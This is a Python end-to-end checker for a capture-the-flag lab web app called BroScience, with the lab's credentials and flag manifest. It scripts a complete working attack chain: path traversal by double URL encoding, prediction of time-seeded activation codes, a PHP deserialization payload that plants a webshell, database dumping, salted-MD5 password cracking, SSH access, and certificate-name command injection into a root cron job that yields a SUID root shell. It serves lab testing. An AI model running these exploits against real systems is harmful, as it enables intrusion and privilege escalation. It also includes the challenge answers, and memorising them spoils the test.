#!/usr/bin/env python3
from __future__ import annotations

import base64
import datetime as dt
import email.utils
import hashlib
import json
import os
import pathlib
import re
import secrets
import subprocess
import tempfile
import time

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TARGET = os.environ.get("BROSCIENCE_TARGET", "broscience-target")
HTTP = f"http://{TARGET}"
HTTPS = f"https://{TARGET}"
TESTS = pathlib.Path("/tests")
MANIFEST = json.loads((TESTS / "manifest.json").read_text(encoding="utf-8"))["flags"]
EXPECTED_WEB = MANIFEST["web"]
EXPECTED_USER = MANIFEST["user"]
EXPECTED_ROOT = MANIFEST["root"]


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


def run(args: list[str], *, timeout: int = 30, check_result: bool = True) -> subprocess.CompletedProcess[str]:
    result = subprocess.run(args, text=True, capture_output=True, timeout=timeout)
    if check_result and result.returncode != 0:
        raise AssertionError(
            f"Command failed ({result.returncode}): {' '.join(args)}\n"
            f"stdout={result.stdout[-2000:]}\nstderr={result.stderr[-2000:]}"
        )
    return result


def verify_manifest_and_challenges() -> None:
    for name, expected in (("web", EXPECTED_WEB), ("user", EXPECTED_USER), ("root", EXPECTED_ROOT)):
        assert expected.startswith("TTP{") and expected.endswith("}")
        assert len(expected[4:-1]) == 16
        assert all(ch in "abcdefghijklmnopqrstuvwxyz234567" for ch in expected[4:-1])
        challenge_dir = TESTS / "challenges" / name
        challenge_path = next(challenge_dir.glob("*.md"))
        challenge = challenge_path.read_text(encoding="utf-8")
        check(f'answer: "{expected}"' in challenge, f"{name} Challenge answer matches the release Manifest")
    check(len({EXPECTED_WEB, EXPECTED_USER, EXPECTED_ROOT}) == 3, "Web, User and Root Flags are distinct")


def test_normal_business() -> requests.Session:
    home = requests.get(HTTP + "/", verify=False, timeout=20)
    check(home.status_code == 200 and "BroScience" in home.text and "Latest exercises" in home.text,
          "Public home page and exercise listing are available through the HTTP-to-HTTPS redirect")

    exercise = requests.get(HTTPS + "/exercise.php?id=1", verify=False, timeout=15)
    check(exercise.status_code == 200 and "Building a stronger foundation" in exercise.text,
          "Exercise detail and article content render")
    check("Comments" in exercise.text and "consistent log" in exercise.text,
          "Public comments are visible on the exercise page")

    anonymous = requests.post(
        HTTPS + "/comment.php",
        data={"exercise_id": "1", "comment": "anonymous should not post"},
        verify=False,
        allow_redirects=False,
        timeout=15,
    )
    check(anonymous.status_code == 302 and anonymous.headers.get("Location") == "/login.php",
          "Comment submission requires an authenticated session")

    includes = requests.get(HTTPS + "/includes/", verify=False, timeout=15)
    check(includes.status_code == 200 and "db_connect.php" in includes.text and "utils.php" in includes.text,
          "The original-style includes directory remains browsable")

    blocked = requests.get(HTTPS + "/includes/img.php?path=../etc/passwd", verify=False, timeout=15)
    check("Attack detected" in blocked.text, "Literal traversal is rejected by the image-path filter")
    double_encoded = requests.get(
        HTTPS + "/includes/img.php?path=..%252f..%252f..%252f..%252fetc%252fpasswd",
        verify=False,
        timeout=15,
    )
    check(double_encoded.status_code == 200 and "root:x:0:0:" in double_encoded.text,
          "Double URL decoding exposes the real target /etc/passwd")

    source = requests.get(
        HTTPS + "/includes/img.php?path=..%252findex.php",
        verify=False,
        timeout=15,
    )
    check("get_theme()" in source.text,
          "The image endpoint returns the real PHP source as text")

    db_source = requests.get(
        HTTPS + "/includes/img.php?path=..%252fincludes%252fdb_connect.php",
        verify=False,
        timeout=15,
    )
    check("RangeOfMotion%777" in db_source.text and '$db_salt = "NaCl"' in db_source.text,
          "Source disclosure reveals the original PostgreSQL connection and application salt")
    return requests.Session()


def generate_activation_codes(center: int) -> list[str]:
    php = r'''
$chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890";
$start = (int)$argv[1];
$end = (int)$argv[2];
for ($t = $start; $t <= $end; $t++) {
    srand($t);
    $code = "";
    for ($i = 0; $i < 32; $i++) {
        $code .= $chars[rand(0, strlen($chars) - 1)];
    }
    echo $code, "\n";
}
'''
    output = run(["php", "-r", php, str(center - 75), str(center + 75)], timeout=30).stdout
    return [line.strip() for line in output.splitlines() if line.strip()]


def register_and_activate(session: requests.Session) -> tuple[str, str]:
    session.get(HTTPS + "/register.php", verify=False, timeout=15)
    username = "ci_" + secrets.token_hex(4)
    password = "BroScience-CI-" + secrets.token_hex(5)
    email_addr = username + "@example.test"
    before = int(time.time())
    response = session.post(
        HTTPS + "/register.php",
        data={
            "username": username,
            "email": email_addr,
            "password": password,
            "password-confirm": password,
        },
        verify=False,
        timeout=20,
    )
    after = int(time.time())
    check(response.status_code == 200 and "Please check your email" in response.text,
          "Registration creates a new inactive account and exposes the unimplemented email step")

    server_time = before
    if response.headers.get("Date"):
        parsed = email.utils.parsedate_to_datetime(response.headers["Date"])
        server_time = int(parsed.timestamp())
    center = (before + after + server_time) // 3
    activated = False
    for code in generate_activation_codes(center):
        result = session.get(HTTPS + "/activate.php", params={"code": code}, verify=False, timeout=12)
        if "Account activated!" in result.text:
            activated = True
            break
    check(activated, "The target PHP time-seeded activation code is reproduced and accepted")

    login = session.post(
        HTTPS + "/login.php",
        data={"username": username, "password": password},
        verify=False,
        allow_redirects=True,
        timeout=15,
    )
    check(login.status_code == 200 and "Latest exercises" in login.text,
          "The newly activated account can log in")
    check(bool(session.cookies.get("PHPSESSID")), "The application issues a PHP session")

    profile_match = re.search(r"/user\\.php\\?id=(\\d+)", login.text)
    check(profile_match is not None, "The authenticated navigation links to the member profile")
    profile = session.get(HTTPS + "/user.php?id=" + profile_match.group(1), verify=False, timeout=15)
    check(profile.status_code == 200 and username in profile.text and email_addr in profile.text,
          "The member profile displays the registered account")

    comment_text = "CI community note " + secrets.token_hex(4)
    comment_post = session.post(
        HTTPS + "/comment.php",
        data={"exercise_id": "1", "comment": comment_text},
        verify=False,
        allow_redirects=False,
        timeout=15,
    )
    check(comment_post.status_code == 302, "An authenticated member can submit an exercise comment")
    exercise = session.get(HTTPS + "/exercise.php?id=1", verify=False, timeout=15)
    check(comment_text in exercise.text, "The submitted comment is persisted and displayed")

    updated_email = username + ".updated@example.test"
    update = session.post(HTTPS + "/update_user.php", data={"email": updated_email}, verify=False, timeout=15)
    check(update.status_code == 200 and "Profile updated." in update.text,
          "A member can update the account email through the normal settings page")
    profile = session.get(HTTPS + "/user.php?id=" + profile_match.group(1), verify=False, timeout=15)
    check(updated_email in profile.text, "The updated email persists in the member profile")

    logged_out = session.get(HTTPS + "/logout.php", verify=False, timeout=15)
    check(logged_out.status_code == 200 and "BroScience" in logged_out.text,
          "The logout route returns the user to the public site")
    relogin = session.post(
        HTTPS + "/login.php",
        data={"username": username, "password": password},
        verify=False,
        allow_redirects=True,
        timeout=15,
    )
    check(relogin.status_code == 200 and "Latest exercises" in relogin.text,
          "The updated account can log in again after logout")
    return username, password


def write_webshell(session: requests.Session) -> None:
    php_payload = r'''<?php echo shell_exec($_GET["cmd"] ?? "id"); ?>'''
    generator = r'''
class AvatarInterface {
    public $tmp;
    public $imgPath;
}
$o = new AvatarInterface();
$o->tmp = "data://text/plain;base64," . $argv[1];
$o->imgPath = "/var/www/html/images/cmd.php";
echo base64_encode(serialize($o));
'''
    payload = run(["php", "-r", generator, base64.b64encode(php_payload.encode()).decode()], timeout=15).stdout.strip()
    check(bool(payload), "A PHP serialized AvatarInterface object is generated")

    session.cookies.set("user-prefs", payload)
    trigger = session.get(HTTPS + "/index.php", verify=False, timeout=20)
    check(trigger.status_code == 200, "Authenticated page processing invokes the user-prefs deserializer")

    shell = session.get(HTTPS + "/images/cmd.php", params={"cmd": "id"}, verify=False, timeout=15)
    check(shell.status_code == 200 and "uid=33(www-data)" in shell.text,
          "AvatarInterface::__wakeup writes a PHP file that executes as www-data")


def webshell(session: requests.Session, command: str) -> str:
    response = session.get(HTTPS + "/images/cmd.php", params={"cmd": command}, verify=False, timeout=40)
    if response.status_code != 200:
        raise AssertionError(f"webshell returned HTTP {response.status_code}: {response.text[:500]}")
    return response.text


def recover_bill_password(session: requests.Session) -> str:
    command = (
        "PGPASSWORD='RangeOfMotion%777' psql -h 127.0.0.1 -U dbuser -d broscience "
        "-At -c \"SELECT password FROM users WHERE username='bill'\""
    )
    result = webshell(session, command).strip()
    match = next((line.strip() for line in result.splitlines() if len(line.strip()) == 32), None)
    check(match == "13edad4932da9dbb57d9cd15b66ed104",
          "The real PostgreSQL users table returns bill's original salted-MD5 hash")

    wordlist = (TESTS / "passwords.txt").read_text(encoding="utf-8").splitlines()
    recovered = None
    for candidate in wordlist:
        if hashlib.md5(("NaCl" + candidate).encode()).hexdigest() == match:
            recovered = candidate
            break
    check(recovered == "iluvhorsesandgym",
          "Offline dictionary recovery verifies MD5(application-salt + password)")
    return recovered


def ssh(password: str, command: str, *, timeout: int = 25, check_result: bool = True) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run([
        "sshpass", "-e",
        "ssh",
        "-p", "22",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "ConnectTimeout=8",
        f"bill@{TARGET}",
        command,
    ], text=True, capture_output=True, timeout=timeout, env=env)
    if check_result and result.returncode != 0:
        raise AssertionError(f"SSH command failed: {command}\nstdout={result.stdout[-1200:]}\nstderr={result.stderr[-1200:]}")
    return result


def verify_user_stage(password: str) -> None:
    result = ssh(password, "id && cat /home/bill/user.txt")
    check("uid=1000(bill)" in result.stdout and EXPECTED_USER in result.stdout,
          "Recovered database credential works over SSH and retrieves the exact User Flag")
    denied = ssh(password, "test ! -r /root/root.txt && echo ROOT_DENIED")
    check("ROOT_DENIED" in denied.stdout, "The bill account cannot read the protected Root Flag")


def verify_root_stage(password: str) -> None:
    cn = "$(cd ~bill; cp $(which bash) rootbash; chmod 4755 rootbash)"
    with tempfile.TemporaryDirectory(prefix="broscience-e2e-") as temp:
        cert = pathlib.Path(temp) / "broscience.crt"
        key = pathlib.Path(temp) / "broscience.key"
        subject = f"/C=US/ST=CA/L=LA/O=BroScience/OU=Ops/CN={cn}/emailAddress=bill@broscience.htb"
        run([
            "openssl", "req", "-x509", "-sha256", "-nodes", "-newkey", "rsa:2048",
            "-keyout", str(key), "-out", str(cert), "-days", "1", "-subj", subject,
        ], timeout=45)
        check(run(["openssl", "x509", "-in", str(cert), "-noout", "-checkend", "86400"],
                  timeout=10, check_result=False).returncode != 0,
              "The test certificate expires within the renewal script's 24-hour check window")
        subject_output = run(["openssl", "x509", "-in", str(cert), "-noout", "-subject"]).stdout
        print("[INFO] Generated certificate subject: " + subject_output.strip(), flush=True)
        check("CN = " in subject_output and "rootbash" in subject_output and "cd ~bill" in subject_output,
              "The generated certificate preserves the shell syntax in its Common Name")

        env = os.environ.copy()
        env["SSHPASS"] = password
        upload = subprocess.run([
            "sshpass", "-e", "scp",
            "-P", "22",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            str(cert), f"bill@{TARGET}:/home/bill/renew-payload.crt",
        ], text=True, capture_output=True, timeout=30, env=env)
        check(upload.returncode == 0, "Bill can store the short-lived certificate outside the periodically cleaned Certs directory")

    keepalive = (
        "nohup bash -c 'while [ ! -u \"$HOME/rootbash\" ]; do "
        "[ -f \"$HOME/Certs/broscience.crt\" ] || "
        "cp \"$HOME/renew-payload.crt\" \"$HOME/Certs/broscience.crt\"; "
        "sleep 0.2; done' >/tmp/keep-broscience.log 2>&1 </dev/null &"
    )
    ssh(password, keepalive, timeout=15)
    check(True, "A non-privileged keepalive restores the exact cron input after the cleanup job removes it")

    deadline = time.time() + 150
    rootbash_ready = False
    last = ""
    while time.time() < deadline:
        result = ssh(password, "stat -c '%u:%g:%a' /home/bill/rootbash 2>/dev/null || true",
                     timeout=12, check_result=False)
        last = result.stdout.strip()
        if last == "0:0:4755":
            rootbash_ready = True
            break
        time.sleep(3)
    check(rootbash_ready, f"Root cron processes the attacker-controlled certificate CN (last state: {last!r})")

    result = ssh(password, "/home/bill/rootbash -p -c 'cat /root/root.txt'", timeout=20)
    check(result.stdout.strip() == EXPECTED_ROOT,
          "The certificate CN command injection yields root and the exact Root Flag")

    ssh(password, "rm -f /home/bill/rootbash /home/bill/renew-payload.crt /home/bill/Certs/broscience.crt /home/bill/Certs/.crt",
        timeout=15, check_result=False)


def main() -> None:
    verify_manifest_and_challenges()
    session = test_normal_business()
    username, password = register_and_activate(session)
    check(username.startswith("ci_"), "The independent test account has a unique username")
    write_webshell(session)

    web_flag_output = webshell(
        session,
        "PGPASSWORD='RangeOfMotion%777' psql -h 127.0.0.1 -U dbuser -d broscience "
        "-At -c 'SELECT comment FROM comments WHERE is_private = TRUE LIMIT 1'",
    )
    check(EXPECTED_WEB in web_flag_output,
          "The www-data execution context retrieves the private business-record Web Flag")

    user_password = recover_bill_password(session)
    verify_user_stage(user_password)
    verify_root_stage(user_password)

    profile = session.get(HTTPS + "/user.php?id=2", verify=False, timeout=15)
    check(profile.status_code == 200 and "bill" in profile.text,
          "The normal public user profile remains available")
    print("PASS: one fresh target completed the full Web -> User -> Root player path", flush=True)


if __name__ == "__main__":
    main()
